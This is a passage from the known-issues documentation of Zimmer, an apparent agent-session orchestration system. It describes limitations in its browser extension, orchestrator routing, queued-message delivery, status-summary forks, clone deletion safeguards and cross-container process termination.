is unmeasured.

### The browser extension's session link uses Zimmer's base URL, which the browser may not reach

The [browser extension](/extend/browser-extension/)'s sent card links to the session on the URL Zimmer
reports, built on `ZIMMER_PROD_BASE_URL`, because the URL the extension sends to can serve the API
only (on Tadas's deployment it is `zimmer-app.tadasant.com`). On a deployment whose base URL is a
name this browser cannot resolve, such as a tailnet address set for a different machine, the message
is still sent and the session still runs, but the link does not open. Open the session from Zimmer
itself, or set the base URL to the address people actually use.

### A browser extension send that outlives its page keeps only failures, and only in memory

The [browser extension](/extend/browser-extension/)'s send is optimistic, and the request belongs to
the service worker, so leaving the page does not cancel it. What leaves with the page is the card.
A send that then succeeds shows nothing anywhere: the session exists, but its link is gone, so find
it in Zimmer. A send that then fails is kept for the next page on the same site the extension opens
on, with a count on the toolbar icon, but only in `chrome.storage.session`. If you never open the
extension on that site again, the count stays and the message is never shown. Quitting the browser before opening the
extension again drops it, and so does Chrome stopping an idle service worker before the answer
arrives. Twenty such failures at most are kept; older ones go first. Once a failed card is on a
page, it lives only there: leaving the page without Copy or Retry drops it.

### An unpacked browser extension does not update itself

The [browser extension](/extend/browser-extension/) is loaded unpacked, so nothing updates it.
Pulling new files is not enough either: Chrome keeps running the service worker it cached at the
last load, browser restarts included, until someone clicks reload on `chrome://extensions`. A copy
that is behind fails in the ways the newer code fixed, with nothing on screen saying it is old,
except a lower version number on that page. Publishing to the Chrome Web Store
([#1203](https://github.com/tadasant/zimmer/issues/1203)) is the fix.

### The baseline orchestrator root can't spawn downstream sessions out of the box

🔴 `zimmer-orchestrator` — the root behind every quick-router / chat-bubble submission — ships with **no**
default artifacts: no routing skill, and no session-orchestration MCP server. It resolves and starts,
but it cannot *route*. A quick-router submission therefore lands as an ordinary agent session cloning
`tadasant/zimmer` at its root, which is rarely what the prompt asked for. Treat the quick router as
"start a session from a prompt", not "dispatch to the right root", until this is finished. The
[browser extension](/extend/browser-extension/) lands on the same root, so it makes this gap more
visible, not less: from any page it is "start a session with this page attached".

The obvious wiring — `default_in_roots: ["zimmer-orchestrator"]` on the `zimmer-sessions` catalog entry —
is deliberately **not** done, because it is unsafe for a stock deployment. `zimmer-sessions`' URL in
the **in-image** catalog is the placeholder `https://zimmer.example.com/...` (only its `X-API-Key`
header is a `${VAR}`, so `SecretsInterpolator` never rewrites the host), and
`RuntimeConfigPostProcessor#retarget_zimmer_servers_to_current_env!` early-returns in production
(`return if Rails.env.production?`). Dev and staging rewrite that placeholder to the instance's real
`ZIMMER_*_BASE_URL`; a **production** instance running the in-image catalog does not, so its router
sessions would dial a dead host and — after `RetryBudget::MCP_CONNECTION` is spent — be failed outright
(`AgentSessionJob` → `session.fail!`).

That prod no-op is only sound under the assumption written into its own comment: that production
"already point[s] at the instance serving the session" — true for an instance running its **own**
catalog via `AIR_CONFIG` (see [Pointing an instance at your own catalog](/air/artifacts/#pointing-an-instance-at-your-own-catalog)),
false for one running the in-image fallback. Both configurations exist, so the safe default is to ship
no session server at all.

The auto-injected `zimmer-self-session` server is unaffected either way: `SelfSessionInjector` builds
its URL from `ZIMMER_*_BASE_URL` directly rather than from the catalog. To give the router real
dispatch, an operator must wire a session-scoped Zimmer MCP server whose URL resolves in *their*
environment — a custom `AIR_CONFIG` catalog with real URLs, or lifting the prod retarget no-op. See
`app/services/runtime_config_post_processor.rb` and `app/services/self_session_injector.rb`.

### The router root's two names split its cost and filter history

`token_usages.agent_root` is a plain string written at spend time, and the router root has two names
(`zimmer-orchestrator` and its deprecated `zimmer-router` alias — see
[The router root's two names](/air/agent-roots/#the-router-roots-two-names)). Nothing rewrites the
old rows, so `CostAnalytics#by_agent_root` reports router spend under both names forever: on
`/costs`, in `get_costs`, and in `GET /api/v1/costs`. The sessions index's agent-root filter is a
datalist over `AgentRootsConfig.all`, so it offers both entries with the history split between them.

Narrowing the Token Spend page inherits the split rather than revealing it: *Only this* on a router row
carries one of the two names, and the resulting page is honest about what it filtered on and silent
about the other half sitting under the sibling name. Compare both rows before reading a router
figure as the router's total.

That is the deliberate price of not rewriting rows. Backfilling `token_usages` and
`sessions.metadata` would collapse the two, but it would also erase the record of which name a
session was actually created under, and the alias exists precisely so that record stays resolvable.

### Every root is indistinguishable to the reverse lookup

All ten roots have `"url": "https://github.com/tadasant/zimmer.git"` and no `subdirectory`: `zimmer`,
`general-agent`, `fleet-maintenance`, `zimmer-orchestrator` and its `zimmer-router` alias,
`catalog-management`, and the four `catalog-mgmt-*` phases. The alias pair are separate catalog
entries with byte-identical coordinates, which is what makes the alias work — and also what makes
them, like the rest, indistinguishable to the reverse lookup.

It was five of twelve before [#67](https://github.com/tadasant/zimmer/issues/67); repointing the
`catalog-mgmt-*` family off the repository that does not exist and onto this one made it ten of ten.
That is a wider blast radius for the same latent fallback, and it was the accepted price of every
root being clonable — a root at a real URL that resolves ambiguously beats a root at a URL that
resolves to nothing.

`AgentRootsConfig#find_for_session` prefers `metadata["agent_root_key"]`, but its fallback matches on
`(url, subdirectory)` and returns the first hit — `zimmer`. Sessions created through
`create_from_agent_root!` (which includes every quick-router session) always carry the key, so for a
root the catalog has this is latent rather than live; but a key-less session, a session whose root
was since removed from the catalog (as `dashboard-reprioritizer` was), or
`Trigger#heal_stale_agent_root!`, will resolve to `zimmer`. Only the display is ambiguous: resuming a
session whose root is gone hands `air prepare` the stored key, and the session ends `failed` with an
unresolvable-root error. Same root cause as [#67](https://github.com/tadasant/zimmer/issues/67).

---

## Sessions

### Reasoning effort is Claude Code only, with no global or agent-root default

🟡 A session's `config.effort` reaches Claude Code as `--effort`. Codex has a reasoning-effort setting
of its own and Pi has thinking levels, but Zimmer passes neither: `ModelCatalog` lists no effort
levels for their models, so a session on either runtime that names one is refused rather than run
without it. Models added from Settings → Models get no levels either, since Zimmer cannot know what
they take.

There is no global or agent-root default for it. A session that names no level runs at the model's
own default. Change that per session, at spawn or with `change_effort`, or per
[trigger](/sessions/triggers/#model-and-effort), for the new sessions that trigger starts.

The levels and defaults are a copy of the model table in Claude Code CLI 2.1.289, kept in
`ModelCatalog::MODELS`. The CLI follows Anthropic's stable channel (`bin/install-claude-code`)
and the `opus`/`sonnet`/`fable` aliases float — so a release can change a model's levels or default
the day after it ships, and the copy only changes when someone edits it. A session that names no
level still runs at the CLI's real default, because Zimmer passes no flag; what goes stale is the
"(model default)" level Zimmer *reports*, and which levels it accepts. And on a session's page the
effort editor offers the levels of the model the page was rendered with, so after changing the
model, reload before changing the effort — the server refuses a level the new model does not take
either way.

### A Codex session's `--json` event log is a second copy of the turn, sitting in the clone

🟡 Capturing Codex's stdout into `codex_events.jsonl`
([#109](https://github.com/tadasant/zimmer/issues/109)) is what lets Zimmer be *told* which rollout is
this session's rather than infer it, but the file is the whole stream, not just the first line Zimmer
reads: it grows for the life of the turn, roughly mirroring the rollout's own content, and nothing
rotates or truncates it mid-turn. Two consequences, and the second is the one worth knowing about.

**Disk.** It is a second copy of a long session's output on the same volume `CloneDiskGuard` sizes new
clones against. Three things bound it: each spawn reopens the file with `"w"`, so a session
accumulates one turn's stream at a time rather than the whole conversation's; the file dies with the
clone; and it is the same trade `codex_stderr.log` already makes.

**It is untracked inside the session's git clone**, at the working-directory root, alongside
`codex_stderr.log` and `codex_last_message.txt` — and nothing excludes any of them. So an agent that
runs `git add -A && git commit` commits its own conversation into the user's branch, and
`CloneArtifactService` (which stages with `git add -A` before diffing) bakes the stream into the
archived working-tree patch. Unlike the stored transcript, that copy does not go through
`TranscriptRedactor`. This is a pre-existing property of the whole set rather than something the
event log introduces, but the event log is much the largest member of it. The fix is one line of
`.git/info/exclude` per clone, covering all four names, and it belongs with whichever service
materializes a clone rather than with the adapter that writes into one.

Truncating the file live is not available: the child holds the descriptor and appends to it, so
anything Zimmer did to the file underneath would move the offsets the child is writing at. The
alternative that costs no disk is a pipe, and that is worse here —
`ProcessLifecycleManager#resume_monitoring` exists precisely because the monitoring loop does not
always outlive the process, and a pipe whose read end goes away leaves the agent writing into a
broken pipe mid-turn.

### An unarchive whose subdirectory is gone still opens a second transcript directory

A re-clone lands back at the path the session already occupied, so a conversation keeps one
transcript directory for its whole life
([transcripts](/sessions/transcripts/#a-re-clone-lands-where-the-old-one-was)). One shape opts out
of that: `UnarchiveSessionService`'s slow path also runs when the clone root is still on disk but
the working directory beneath it — an agent root's `subdirectory` — is not. Something is standing at
the old path, so `SessionClonePath.for_recreate` declines it (`git clone` refuses a non-empty
destination, and its rollback deletes whatever it was aimed at), a fresh path is generated, and that
session writes its conversation under a second slug.

It is rare, it is bounded at one extra directory per occurrence rather than one per resume, and
`OrphanTranscriptDirectoryCleanupJob` reclaims the stray on its six-hourly pass. Reclaiming the old
path instead would mean deleting a clone root this service did not create and cannot vouch for,
which is a worse trade than one leaked directory.

### A re-clone can still be caught by an in-place delete

`AtomicCloneRemoval` normally renames a clone aside before deleting it, which is what makes the path
safe to re-clone into the moment it disappears. Its fallback — taken on `EXDEV`, or when the rename
is refused — `rm -rf`s the live path instead. `SessionClonePath` declines a path with a sibling
`<clone>.deleting-<hex>` marker beside it, and `GitCloneService` claims a caller-supplied
destination with `mkdir` and falls back to a generated path when it loses, so the two of them close
the window from both ends. What is not covered is a markerless in-place strip — the marker write is
best-effort and logs when it fails. The cost is a clone that fails to create and retries, not a
corrupted one.

### A retired queued message is recorded, not re-delivered

Archiving a session moves whatever is still queued for it to `undelivered`
([lifecycle](/sessions/lifecycle/)). That closes the silence — the archive line names the messages,
an alert fires (unless the caller forced past the archive guard, having been shown the messages —
that discard is recorded on the log plane instead of paged), and the queue can no longer claim a
delivery that is not coming — but nothing
re-routes them. If the session is later unarchived, the retired messages stay retired: `undelivered`
is terminal precisely so a weeks-old message cannot arrive as if it had just been sent. Getting the
content acted on means someone re-sending it.

Every caller-facing archive surface refuses over a queued message in every state, and `force` is the
deliberate override ([lifecycle](/sessions/lifecycle/)) — so the retirement path runs on a forced
archive or a system-initiated one, and in both cases someone or something has already decided the
message is going. The check and the transition run under one `FOR UPDATE` lock on the session row
(`Sessions::ArchiveGuard.guarded_archive!`), which every enqueue serializes on through its
foreign-key check, so a message committed before the archive is refused rather than stranded
([#1139](https://github.com/tadasant/zimmer/issues/1139)). One committed after it is the
already-archived case below. What it does not do is re-route the content: getting it acted on still means a
human re-sending it.

**Deleting a session is the uncovered path, and it is worse than archiving one.** `DELETE
/api/v1/sessions/:id` and its web twin consult nothing, and `Session has_many :enqueued_messages,
dependent: :destroy` means the rows are destroyed outright rather than retired — so there is no
`undelivered` record, no archive line naming what was lost, and no alert. Now that every archive
surface refuses, delete is the only caller-facing way left to drop a queued message in silence.

System-initiated archives — `HealthMonitorService`'s stale sweep, status-summary fork cleanup,
`SessionStatusSummaryHarvestJob` — do not consult the guard at all, so they discard silently apart
from the record the retirement leaves. That is deliberate (a refusal they could hit would be a
fleet-wide stuck state with no human to clear it), but it does mean a queue on a session the stale
sweep reaches is discarded without anyone being asked.

Nothing stops a *new* `pending` row being created for an already-archived session either — the three
`create` surfaces have no session-status guard, unlike `follow_up` and `send_now`, which reject an
archived target. That re-creates the stranded state after the archive callback has already run.
Tracked separately in [#549](https://github.com/tadasant/zimmer/issues/549). Those same surfaces are
equally unguarded against a session in `needs_input`, but that case is now handled rather than
refused: an `after_create_commit` hook schedules the delivery, because an idle session is exactly
the condition the message is waiting for.

### An older iOS app cannot edit a queued message that holds several

Messages queued during a turn share one row. An app build from before that sends an edit as the row's
whole text, which would drop any message that joined since and lose who wrote what, so the server
answers `409` and the app shows the error. Updating the app fixes it. Reading, deleting and sending
such a message work in the older build.

### Seven states still hold a queued message on an idle session

A session no longer comes to rest with a message queued for it, in **either** resting state — the
`pause` transition and the `after_create_commit` hook both schedule the delivery for `needs_input`
and `waiting` alike ([lifecycle](/sessions/lifecycle/)). The invariant has edges.

`EnqueuedMessageDrainJob` refuses to deliver in seven states, and in each the message waits for that
state to clear rather than for anyone to notice: blocked on an MCP elicitation (the agent process is
still alive), parked by `AuthOutageParkService` on a quota or auth wall, `paused_by: "mcp_retry"`
with a retry already scheduled, and — for a session resting in `waiting` — already driven by a live
job, holding no runtime session id, held at the spot gate, or paused in the spot queue. Each is the
right call: delivering would spawn a second process against one clone, burn the message on the wall
that caused the park, race a live first start, hand it to a fresh start that discards it, or churn
its position against a gate that is already going to run it. Each ends in the message going out on
the turn that follows. But a park or a hold that never clears holds the message indefinitely, and
nothing says so.

A session in `failed` holds its queue too; the recovery sweeps prefer a queued message when they
auto-continue one — and since [#566](https://github.com/tadasant/zimmer/issues/566) so does every
resume that injects a `SYSTEM_RECOVERY` nudge, at `AgentSessionJob`'s choke point — so it usually
goes out, but only if something reaches the session at all.

The terminal case is an alert, not a resolution. After three failed attempts the job stops and pages,
leaving the messages `pending` — deliberately, because they are still deliverable and retiring them
to `undelivered` would destroy a message to record that one job could not deliver it. What that means
in practice is that the invariant is restored by a human giving the session a turn, and until then
the session is idle with work queued for it — and any session watching it for `session_needs_input`
is woken, because a session stuck at rest is a rest (see the settle-window entry below).

### A `session_needs_input` wake arrives up to 30 seconds late

`pause` fires at every turn boundary, including boundaries the session leaves again microseconds
later, so `session_needs_input` is held for `SessionStateMachine::NEEDS_INPUT_SETTLE_WINDOW` and
dropped unless the session is still at rest when the window closes — see
[a turn boundary is not a rest](/sessions/lifecycle/#a-turn-boundary-is-not-a-rest).

The cost is latency on the one event that can flap. A session waiting on a peer that pauses to ask a
question learns about it up to 30 seconds after the fact, and `AoEventTriggerJob` runs on its own
queue precisely *because* wakes are latency-sensitive. `session_failed` and `session_archived` are
not settled and still fire on the transition, so the event that ends most waits — a child
self-archiving — is unaffected. Broadcast (unscoped) `session_needs_input` conditions inherit the
delay too, which matters for a trigger that spawns a session on any autonomous session going idle.

The window is a constant with no per-trigger override, on the grounds that no caller wants a wake
about a state the watched session had already left. If a use case ever does need the un-settled edge,
it needs a new option rather than a smaller constant.

There is a second edge in the other direction. The rest check is status-only, so a session whose
queued message is still undelivered when the window closes — the three refusals that can hold a
session in `needs_input`, above — **does** wake its watchers. That is deliberate: nothing re-emits
this event, so suppressing there would lose the wake rather than delay it. The consequence is that
those three states also mean a watcher gets woken about a session that is idle with work stuck
behind it, which is the honest signal but not a finished one. The other four refusals are
`waiting`-only, and `resting_in_needs_input?` is false for them, so they cannot produce this wake at
all.

### 🔴 Every turn a session finishes costs a second agent turn, for the Status summary

The [Status summary](/sessions/status-summary/) is generated by **forking the session** — copying its
clone directory and running one more agent turn against the copy. The automatic trigger is the
session coming to rest, and every turn a session completes ends in exactly that transition. So on a
busy fleet the steady-state cost is roughly one extra agent turn and one extra repository copy **per
completed turn, per session**, until the fork is harvested and archived.

That is the design that was asked for, and the fork is what makes the summary specific enough to link
to a message index rather than paraphrase. But it is not a cheap feature, and there is no rate limit,
no minimum interval, and no off switch beyond not looking at it. On the automatic path
`SessionStatusSummaryGenerator` refuses when the session has not moved since the last summary — which,
on a turn boundary, it always has — when the session is in the trash, when its clone has been
reclaimed, and when there is structurally nothing to summarize (no transcript, or a session that is
itself a summary fork).

Mitigations already in place: only resting transitions trigger it (a resume into `running` does not),
a generation already in flight is never duplicated, the copy leaves out installed-dependency trees
(`vendor/bundle`, `**/node_modules`) that the summarizer never uses, the fork is archived immediately
on harvest so the clone copy is reclaimed on the normal trash path, and rendering the panel or reading
the session over MCP/REST never generates.

### A regenerated summary for an old session is written in an empty directory

Pressing **Regenerate** on a session archived long ago works, but not by restoring anything.
`DeferredCloneCleanupJob` deletes an archived session's clone once the undo window closes,
so there is no working tree left to fork; the fork is given an **empty, freshly `git init`ed
directory** to run in instead (empty so there is nothing to read, a repository because `codex exec`
refuses to start outside one), and answers from the conversation Zimmer forked it with.

That is sound for the summarizer, which is told not to run tools — but it is a real constraint on what
the blurb can contain. A summary fork for a session whose clone is gone cannot read a file, check out
a branch, or run `git log` against any real history; anything not in the transcript is not available
to it. In practice the
prompt already forbids all of that, so the difference shows up only if the summary prompt ever grows a
step that touches the filesystem. It would silently degrade for exactly the old sessions this path
exists to serve.

The scaffolded directory belongs to the fork, is reclaimed when the fork is archived on harvest, and
nothing about the source session is restored, mutated, or left behind. See
[Status summary](/sessions/status-summary/#what-a-scaffolded-fork-leaves-behind).

### A transcript that cannot be stored is deleted after four days

Clone cleanup stores a session's transcript before it deletes the file, and keeps both while it
cannot ([Nothing deletes a transcript that is not stored](/sessions/transcripts/#nothing-deletes-a-transcript-that-is-not-stored)).
After four days it deletes them anyway and reports the loss, so that one unreadable file does not
hold a clone for ever. Token usage gets one attempt: if the scan made just before the deletion fails,
usage that no ten-minute sweep had seen is lost, and the ERROR line is the only record of it.

### The last-moment clone ownership check can refuse a legitimate delete

Every clone deletion by a reaper goes through `CloneReaper`, which re-asks the database who owns the
directory at the instant of deletion and refuses if a live session still does — see
[A clone is only deleted if nobody live still owns it](/operate/background-jobs/#a-clone-is-only-deleted-if-nobody-live-still-owns-it).
It closes the window that destroyed three sessions' uncommitted work on 2026-09-02
([#808](https://github.com/tadasant/zimmer/issues/808)), and it is deliberately biased toward
refusing.

Two ways that bias costs something:

- **Ownership is matched on the basename as well as the path.** That is what makes the check immune
  to a `clone_path` stored under a relocated or symlinked base. Clone basenames carry a timestamp and
  four random bytes, so a collision is effectively impossible — but if one ever happened, the guard
  would refuse to delete a genuinely dead clone because an unrelated live session shares its name.
- **It fails closed.** If the ownership query cannot be answered — the database is down, the
  connection pool is exhausted — nothing is deleted for as long as that lasts. Under sustained disk
  pressure that is the worse of the two failures to have chosen, because `CloneDiskGuard`'s
  reclamation path cannot free anything either.

Both cost disk, and disk is reclaimed by the next sweep. The alternative failure is a running agent's
uncommitted work, which exists nowhere else.

That bias is also why the failed-clone rollback paths (`GitCloneService#discard_failed_clone`,
`ForkSessionService#discard_partial_clone`) deliberately do **not** go through the guard. They
dispose of a directory the caller just created and no session references, so there is nothing to
protect — and a refusal there would leave a partial tree that makes the next `git clone` fail with
"destination path already exists", which is not classified as transient, turning a retryable clone
failure into a permanent session failure.

An unarchive is protected by a **time-bounded marker**, not by its status: `unarchive_started_at` is
honoured for `Session::UNARCHIVE_GRACE_PERIOD` (30 minutes). An unarchive that somehow outran that —
a `git clone` riding out the full timeout plus every retry, behind a very slow artifact replay — is
back to being reapable while it is still running. The bound is the price of not letting an unarchive
that crashes between the stamp and the `ensure` pin a clone on disk forever.

### A clone delete that cannot rename falls back to a non-atomic in-place delete

Clone deletion goes through `AtomicCloneRemoval`: the clone is renamed to a sibling
`<clone>.deleting-<hex>` tombstone and the tombstone is deleted. `rename(2)` is atomic within a
filesystem, so an interrupt — a deploy, a SIGTERM, the worker container being recreated — leaves
either the whole tree at the clone's path or nothing at it, never a half-tree wearing the clone's
name. Whatever is left behind is a tombstone, which no consumer resolves and which the sweeps in
`StaleCloneCleanupJob` (hourly) and `OrphanCloneFilesystemCleanupJob` (six-hourly) reap.

The residue is the case where the rename itself cannot be done — a cross-device rename (`EXDEV`, if
the clones base were ever a mount point with the clone below it) or a permission error. Skipping the
delete there would leak the bytes forever and, on the archive path, leave a caller believing the
clone is gone, so the fallback is the old in-place `rm -rf`. In that narrow case an interrupt can
still mangle the tree — the pre-existing hazard, taken visibly rather than silently. Two things make
it visible: it logs at `.error`, which is loud enough to page; and it drops a sibling
`<clone>.deleting-<hex>` marker *file* before deleting, so an interrupt leaves a half-tree that is
labelled and reapable rather than anonymous. The marker is removed when the delete finishes. That
labelling is also what makes "the fallback did not fire" a checkable claim — it is how #808 was
triaged, and it is only worth anything if the line is loud enough to have been there.

Two smaller edges remain. The tombstone is only unresolvable by *name*: a process that already holds
an open path inside the clone keeps reading it as the tree is unlinked. And the per-session
directories `StaleCloneCleanupJob` sweeps — scratch, the Claude config dir, the two prompt-attachment
trees, an isolated session's HOME — are still deleted in place; they are not clones and nothing resolves a partial one as state,
but an interrupt there still leaves a subset behind.

The guards from [#411](https://github.com/tadasant/zimmer/issues/411) stay in place either way:
archive does not preserve a mass-deletion tree as uncommitted work, and unarchive refuses to replay
one. Historically this was not rare — on 2026-08-12, the day that guard shipped, it defused nine
clones across nine sessions in one afternoon, and a read-only scan of the production clones directory
that evening found 20 of 87 clones carrying a mass-deletion tree, both figures recorded in
[#415](https://github.com/tadasant/zimmer/issues/415). `MangledCloneReportJob` is what keeps that
number visible day to day, and with the origin fixed in
[#412](https://github.com/tadasant/zimmer/issues/412) it is the signal for whether anything still
produces one.

### A session that deletes 50+ tracked files and nothing else loses those deletions on archive

The guard above separates corruption from work by shape: 50 or more deleted tracked files, and
deletions making up 95% or more of the patch. A session whose only uncommitted change is the deletion
of 50+ tracked files — "drop the vendored directory", "delete the obsolete fixtures" — has exactly
that shape, so archive drops those deletions from `working_tree.patch` and the files come back on
unarchive. The tolerance is narrow: a patch of 60 deletions needs 4 or more non-deletion entries to
stay out of the net, and one or two edits alongside the deletions are not enough.

What is lost is bounded — every dropped file still exists at `HEAD`, so `git rm` reproduces the work
in seconds — and it is not silent: the drop is logged at `.warn`, counted in the artifact metadata as
`dropped_deletions`, and stamped on the session as `mangled_clone_dropped_deletions`. Committing the
deletions before the session is archived avoids it entirely, since commits travel in the bundle
rather than the patch.

It is a `.warn` and not an `.error` because the archive-side refusal is self-healing, and paging for
each one buried the signal it was meant to carry: nine pages in one afternoon, for nine sessions that
all archived fine. The frequency is reported once a day in aggregate by `MangledCloneReportJob`
instead — see [Counting mangled clones](/operate/background-jobs/#counting-mangled-clones-without-paging-for-each-one).
The trade is deliberate: a session that legitimately deletes 50+ tracked files loses those deletions
with a warning rather than an alert, so nobody is told about *that* particular loss at the moment it
happens.

### A fork of a live clone is retried, so a fork that cannot be made now fails three times slower

`ForkSessionService` copies a clone that other processes are still writing to, and a file that
vanishes between enumeration and stat aborts the copy. That is retried — `COPY_RETRY_DELAYS` gives it
three attempts — which fixes the failure but multiplies the *failure* path: a copy that used to die
after one walk of the tree now walks it up to three times, plus 2.5 seconds of backoff, before giving
up.

The **user-initiated** fork paths (`SessionsController`, `Api::V1::SessionsController`, and the
`action_session` MCP tool) all run the fork synchronously inside the request, so a fork that cannot be
made holds a request thread for the whole of that and may hit a proxy timeout before it can return
"Failed to fork session". The budget is deliberately small for exactly this reason. Automatic
**summary** forks run in a GoodJob worker where the wait costs nothing but a thread, and they exclude
the dependency trees that make the copy slow in the first place.

The retry rides out a tree being *written to*, not a tree being *rebuilt*: a copy racing a
`bundle install` that runs for half a minute can exhaust all three attempts and still fail.

### Work an unarchive could not restore is kept on disk, out of reach

When preserved commits or edits do not go back into the clone, unarchive keeps them in the session's
artifacts directory and says so on its timeline. Nothing tries them again, and nobody without a shell on
the host can read them. They are deleted when the session's trash is emptied, or a day after the session
fails.

### A failed artifact preservation holds a whole clone for four days

When `CloneArtifactService#create_artifacts` fails, `DeferredCloneCleanupJob` cannot delete the clone
— it is the only remaining copy of that session's unpushed work — so it holds it for
`TRASH_RETENTION_PERIOD` and lets `EmptyTrashJob` reap it at the deadline. The alternative, deleting
the work because the copy of it failed, is worse. What the hold costs, for as long as it lasts:

- The clone's `.env` sits on disk for four days rather than the hour `StaleCloneCleanupJob` would
  have taken, and [that file carries the real Slack bot token](#every-agent-session-clone-carries-the-slack-bot-token-and-the-alert-channel-id).
- So does the whole tree, `node_modules` and `vendor/bundle` included, with nothing capping how many
  such clones accumulate.
- The session's Docker Compose resources stay up until the deadline, because teardown happens on the
  delete path this branch returns before. (`EmptyTrashJob` does tear them down; the one-hour stale
  sweep never did, so the hold trades a longer leak for one that actually ends.)

Unarchiving inside the window takes `UnarchiveSessionService`'s quick path, which adopts the clone
as it stands — it applies none of the mass-deletion validation the artifact path applies, so a clone
that is itself mangled is restored mangled. Preservation failing at all is loud: it logs at `.error`
and writes a `warning` to the session's own log.

### A status-summary fork's working directory is empty, and does not know it

A summary fork gets a scaffolded `git init` directory rather than a copy of the source session's
clone, because the summarizer reads a conversation and never builds, boots or opens anything
([#771](https://github.com/tadasant/zimmer/issues/771)). Two edges come with that:

- The prompt tells the fork not to run tools, but that is an instruction, not a constraint. A fork
  that ignores it finds an **empty repository** — one commit-less `git init`, plus Zimmer's own
  `.mcp.json` and whatever `air prepare` injected beside it, and nothing of the source repo. It fails
  immediately and visibly rather than reporting on the wrong tree, which is the better of the two
  failures, and it is the same directory a forced regeneration has always been given for a session
  whose clone was reclaimed long ago.
- That directory reads as **dirty** to `CloneArtifactService` — an untracked `.mcp.json` in a
  commit-less repository is a non-empty `git status --porcelain` — so `DeferredCloneCleanupJob`
  preserves artifacts and holds the clone for `TRASH_RETENTION_PERIOD` instead of deleting it
  immediately. This is not new: a summary fork's clone was already dirty by way of the source's
  uncommitted work. What changed is that the preserved artifacts are now near-empty rather than a
  real bundle and patch, which is strictly less to keep.

Neither affects a user-initiated fork, which copies the tree whole apart from the directories no copy
can relocate — see below.

### A copied clone drops the virtualenv, and only the virtualenv

`NonRelocatableClonePaths` keeps a clone copy — a fork, or `clones:relocate` — from carrying a Python
virtualenv whose console-script shebangs name the clone it came from
([#671](https://github.com/tadasant/zimmer/issues/671), and
[A copied clone sheds what it cannot relocate](/sessions/spawning/#a-copied-clone-sheds-what-it-cannot-relocate)
for why that failed silently). Four edges come with it:

- **It is prospective.** A clone relocated before this shipped still holds an environment pointing at
  its predecessor. Nothing sweeps for those, deliberately: deleting a directory inside a live
  session's working tree is the exact hazard the copy-never-move rule exists to avoid. `rm -rf .venv
  && uv sync` repairs one.
- **A fork of a Python repo starts without an environment**, and finds out when it runs something.
  That is the trade the fix makes — a loud failure that a warm `uv sync` clears in seconds, in place
  of a silent one that runs the wrong checkout's sources.
- **Only virtualenvs are detected.** They are matched by their `pyvenv.cfg` marker plus the `bin/` or
  `Scripts/` directory beside it, which together are definitive. Nothing else is: npm and pnpm write
  `node_modules/.bin` shims as *relative* symlinks with `#!/usr/bin/env node` shebangs, so they
  survive relocation, and blanket-dropping `node_modules` would cost every fork a reinstall to fix a
  hazard that layout does not have. A tool that wrote absolute paths into an ignored directory would
  still be carried, and would need its own detector.
- **A repository that *tracks* a whole virtualenv would have it pruned from the copy.** The script
  directory in the detection rule is what keeps a tracked bare `pyvenv.cfg` fixture out of it, but a
  committed environment is indistinguishable from an installed one. The fork's tree would then be
  missing tracked files, which `CloneArtifactService` reads as deletions — and a committed
  environment of 50+ files, deleted with nothing else changed, trips the
  [mass-deletion guard](#a-session-that-deletes-50-tracked-files-and-nothing-else-loses-those-deletions-on-archive) on a clone that
  is merely pruned. The source clone is untouched either way. No repository Zimmer runs does this.

The scan that finds them walks the source tree once before the copy, skipping `.git`,
`node_modules`, `vendor/bundle`, and whatever the caller is already excluding — ~180 ms on Zimmer's
own clone, against a copy of the same tree that costs seconds. It never follows a symlinked
directory, which both matches what the copy does with one and makes a symlink loop impossible.

### A process in another container cannot be terminated, only left alone

`ProcessTerminationService` signals a pid only once it has matched it against the identity recorded
at spawn — same boot, same PID namespace, same start time
([How a process actually gets terminated](/sessions/lifecycle/#how-a-process-actually-gets-terminated)).
A recycled pid is therefore never signalled. A pid recorded in **another PID namespace** is not
signalled either, and the service reports `:unverifiable` instead: it cannot see that process, so it
does not know whether the process is running. It does not claim `:already_dead`.

That is the honest answer, not a way to reach the process. `ProcessTerminationService` has no way to
hand a termination to the container that owns the pid. Two user actions already have one of their
own: an interrupt from the web process hands the pid to the session's worker through
`interrupt_terminate_pid`, and a pause flips the session's status, which the worker's monitoring
loop acts on. A pause from the web process does call the service, and for a worker's pid it now gets
`:unverifiable` and leaves the kill to the worker. It no longer signals whatever holds that number
in `web`. The recovery paths run in the `worker` container in production, so a foreign pid there was
recorded by a worker container that has been replaced. Usually the container runtime took that
process down with the container. During a deploy's cutover the old worker can still be draining, and
a session `SessionRecoveryService` restarts in that window can briefly have two agents running. The
same is true of any future deployment that runs agents in more than one live container at once.

A pid with **no usable recorded identity** — the orphan cleanup's pids, which come from a host scan
made moments earlier, a session spawned before identities were recorded, or an identity captured
without a start time or for a different pid — is pinned to whatever holds it when termination
starts, and re-checked before every signal. That protects the ladder from a pid that changes hands
part-way through. It cannot show that the pinned process is the one the caller meant. A host with
**no `/proc`** (macOS development) has nothing to pin or compare, so there termination runs on `ps`
and signal 0 alone, recycled pids included.

The identity is written just after the spawn. A termination that runs in the gap, or after a failed
write, compares the pid against the previous turn's identity. If the new process happened to get the
same pid number, it is refused as `:recycled` or `:unverifiable`. Being this process's own child
does not settle it, because every session's agent in a worker is that worker's child. So the gate
does not trust child-ness over the recorded identity.

Between the `/proc` read and the `kill` there is still a window of microseconds that only a pidfd
would close, and Ruby's standard library does not expose one.

Tracked in [#365](https://github.com/tadasant/zimmer/issues/365).

### A log-streaming thread that will not stop is abandoned, not killed

`AgentSessionJob::LogStream#stop!` asks the log-streaming thread to finish and waits
`LOG_STREAM_STOP_TIMEOUT` (5s) for it. If the thread has not finished by then, nothing else happens:
it is left running, and the job moves on. That is deliberate — the thread writes to Postgres, and
`Thread#kill` inside Active Record's connection setup is what poisoned a pooled connection and took
out an unrelated GoodJob thread in [#706](https://github.com/tadasant/zimmer/issues/706). See
[The streaming thread is asked to stop, never killed](/sessions/spawning/#the-streaming-thread-is-asked-to-stop-never-killed).

What that leaves is bounded but real. The stop flag caps the thread at one more iteration, so it
finishes and exits on its own — but in the meantime it is a thread nobody is waiting for, and on the
recovery-restart paths a second streaming thread is already running for the replacement process. The
overrun is logged at `warn` (`"Log-streaming thread for session N did not stop within 5s"`), which is
the only signal an operator gets; nothing counts it, and no alert fires on it.

### A stopped streaming thread stops reading its stderr file, and a truncated one goes unread

Every runtime adapter derives the stderr log path deterministically from the working directory and
reopens it with mode `"w"` at spawn, so a recovery respawn truncates the file underneath a streaming
thread still holding a byte offset into the old process's output. `stream_stderr_lines` detects the
